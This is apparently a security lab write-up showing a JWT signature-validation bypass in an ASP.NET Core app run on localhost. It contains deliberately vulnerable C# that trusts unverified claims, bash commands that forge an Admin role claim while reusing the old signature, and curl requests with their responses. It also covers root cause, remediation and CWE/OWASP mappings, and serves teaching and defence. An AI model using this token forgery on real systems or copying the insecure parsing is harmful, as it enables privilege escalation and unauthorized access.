# JWT-01 — Signature Validation Bypass

## Overview

This lab demonstrates a critical JWT implementation flaw in which an application reads and trusts claims from a JSON Web Token without validating its cryptographic signature.

An authenticated user with the `User` role can modify the JWT payload and change the role claim to `Admin`. Because the vulnerable implementation only decodes the token and does not verify its signature, the modified claim is trusted and administrative access is granted.

The secure implementation rejects the same tampered token during authentication.

---

## Vulnerability

**Type:** JWT Signature Validation Bypass
**Impact:** Privilege Escalation / Authorization Bypass
**Affected endpoint:** `GET /api/vulnerable/admin`
**Secure endpoint:** `GET /api/admin`

The vulnerable implementation uses `JwtSecurityTokenHandler.ReadJwtToken()` to parse the JWT and constructs a `ClaimsPrincipal` directly from the token claims.

Reading a JWT is **not equivalent to validating it**.

No cryptographic verification is performed before the claims are trusted.

---

## Vulnerable Implementation

The vulnerable service reads the JWT payload without validating its signature:

```csharp
public ClaimsPrincipal? ReadTokenWithoutValidatingSignature(string token)
{
    var handler = new JwtSecurityTokenHandler();

    if (!handler.CanReadToken(token))
    {
        return null;
    }

    var jwt = handler.ReadJwtToken(token);

    var identity = new ClaimsIdentity(
        jwt.Claims,
        authenticationType: "VulnerableJwt"
    );

    return new ClaimsPrincipal(identity);
}
```

The administrative endpoint then trusts the role obtained from those unverified claims:

```csharp
var role = principal.Claims
    .FirstOrDefault(c =>
        c.Type == ClaimTypes.Role ||
        c.Type.EndsWith("/role"))
    ?.Value;

if (role != "Admin")
{
    return Results.Forbid();
}
```

The application therefore makes an authorization decision based on attacker-controlled data.

---

## JWT Structure

The legitimate token issued to the user follows the standard JWT structure:

```text
HEADER.PAYLOAD.SIGNATURE
```

Decoded header:

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

The legitimate payload contains the following role claim:

```json
{
  "sub": "1",
  "unique_name": "alice",
  "http://schemas.microsoft.com/ws/2008/06/identity/claims/role": "User",
  "iss": "Murayama.JwtSecurityLab",
  "aud": "Murayama.JwtSecurityLab.Client"
}
```

The relevant authorization information is:

```text
role = User
```

---

## Baseline — Legitimate User

A legitimate JWT belonging to Alice contains the `User` role.

Request:

```bash
curl -i http://localhost:5227/api/vulnerable/admin \
  -H "Authorization: Bearer $TOKEN"
```

Response:

```text
HTTP/1.1 403 Forbidden
```

This is the expected behavior because Alice does not have administrative privileges.

---

## Attack Scenario

An attacker obtains their own valid JWT after authenticating normally.

Because JWT payloads are Base64URL encoded rather than encrypted, the attacker can decode and inspect the token contents.

The attacker identifies the authorization claim:

```text
User
```

and modifies it to:

```text
Admin
```

The original cryptographic signature is preserved.

This makes the resulting token cryptographically invalid because the payload no longer matches the signature.

A correctly implemented JWT validator must therefore reject it.

---

## Exploitation

### 1. Split the JWT

```bash
HEADER=$(echo "$TOKEN" | cut -d '.' -f1)
PAYLOAD=$(echo "$TOKEN" | cut -d '.' -f2)
SIGNATURE=$(echo "$TOKEN" | cut -d '.' -f3)
```

### 2. Inspect the payload

```bash
echo "$PAYLOAD" | tr '_-' '/+' | base64 -d 2>/dev/null
```

The token contains:

```text
.../claims/role":"User"...
```

### 3. Modify the role claim

Create a new payload where:

```text
User
```

is replaced with:

```text
Admin
```

```bash
TAMPERED_PAYLOAD=$(echo "$PAYLOAD" | \
  tr '_-' '/+' | \
  base64 -d 2>/dev/null | \
  sed 's/"User"/"Admin"/' | \
  base64 | \
  tr -d '\n=' | \
  tr '+/' '-_')
```

Verify the modified payload:

```bash
echo "$TAMPERED_PAYLOAD" | tr '_-' '/+' | base64 -d 2>/dev/null
```

The claim now contains:

```text
.../claims/role":"Admin"...
```

### 4. Reconstruct the JWT

The original signature is intentionally reused:

```bash
TAMPERED_TOKEN="$HEADER.$TAMPERED_PAYLOAD.$SIGNATURE"
```

The resulting JWT contains an administrative role but an invalid signature.

---

## Secure Endpoint Verification

Send the tampered JWT to the correctly protected administrative endpoint:

```bash
curl -i http://localhost:5227/api/admin \
  -H "Authorization: Bearer $TAMPERED_TOKEN"
```

Result:

```text
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Bearer error="invalid_token"
```

The secure authentication middleware rejects the token before authorization occurs.

This is the expected behavior.

---

## Vulnerable Endpoint Exploitation

Send exactly the same tampered JWT to the vulnerable endpoint:

```bash
curl -i http://localhost:5227/api/vulnerable/admin \
  -H "Authorization: Bearer $TAMPERED_TOKEN"
```

Result:

```text
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Server: Kestrel
```

The attacker successfully accesses an administrative resource using a JWT with an invalid signature.

---

## Result Comparison

| Token                         | Endpoint                |             Result |
| ----------------------------- | ----------------------- | -----------------: |
| Legitimate Alice JWT (`User`) | `/api/vulnerable/admin` |    `403 Forbidden` |
| Tampered Alice JWT (`Admin`)  | `/api/admin`            | `401 Unauthorized` |
| Tampered Alice JWT (`Admin`)  | `/api/vulnerable/admin` |           `200 OK` |

The secure endpoint rejects the modified JWT.

The vulnerable endpoint trusts the attacker-controlled role claim and grants administrative access.

---

## Root Cause

The vulnerability is caused by treating JWT parsing as JWT validation.

The vulnerable implementation performs:

```csharp
handler.ReadJwtToken(token);
```

This parses the JWT structure and exposes its claims but does not establish that the token was issued by a trusted party.

The application then uses those unverified claims for authorization.

A JWT must not be trusted merely because:

* its structure is valid;
* it can be Base64URL decoded;
* its claims contain expected values;
* it contains a signature field.

The signature must be cryptographically validated using the expected key and algorithm before any security-sensitive claim is trusted.

---

## Impact

Successful exploitation allows an authenticated low-privileged user to modify authorization claims contained in their JWT.

In this lab, the attacker changes:

```text
User → Admin
```

This results in vertical privilege escalation and unauthorized access to administrative functionality.

Depending on the affected application, similar manipulation could expose:

* administrative endpoints;
* sensitive user information;
* privileged operations;
* protected API resources;
* account-management functionality.

---

## Secure Implementation

The secure endpoint uses ASP.NET Core JWT Bearer authentication and validates the token before authorization.

Relevant validation controls include:

```csharp
ValidateIssuer = true;
ValidateAudience = true;
ValidateIssuerSigningKey = true;
ValidateLifetime = true;
```

The expected signing key is explicitly configured:

```csharp
IssuerSigningKey = new SymmetricSecurityKey(
    Encoding.UTF8.GetBytes(jwtSettings.Key))
```

Therefore, modifying the payload invalidates the signature and causes authentication to fail.

---

## Remediation

Applications should never make authorization decisions using claims extracted from an unvalidated JWT.

JWT validation should include, where applicable:

* cryptographic signature validation;
* explicit algorithm restrictions;
* trusted signing keys;
* issuer (`iss`) validation;
* audience (`aud`) validation;
* expiration (`exp`) validation;
* other application-specific claims.

In ASP.NET Core, authentication and authorization should normally be delegated to the framework's validated authentication pipeline rather than manually parsing bearer tokens inside endpoints.

---

## Security Classification

**Category:** JWT Signature Validation Failure / Improper Authentication

**Primary impact:** Vertical Privilege Escalation

Relevant weakness classifications include:

* **CWE-347 — Improper Verification of Cryptographic Signature**
* **CWE-285 — Improper Authorization**

OWASP-related mappings:

* **OWASP API Security Top 10 2023 — API2:2023 Broken Authentication**
* **OWASP Top 10 — A07 Identification and Authentication Failures**

The primary weakness demonstrated by this lab is failure to cryptographically verify the JWT before trusting its claims.

---

## Key Takeaway

> A JWT that can be decoded is not necessarily a JWT that can be trusted.

JWT payloads are readable and attacker-controlled until their authenticity and integrity have been cryptographically verified.

The secure implementation rejects the modified token with `401 Unauthorized`, while the vulnerable implementation trusts the forged `Admin` claim and returns `200 OK`.
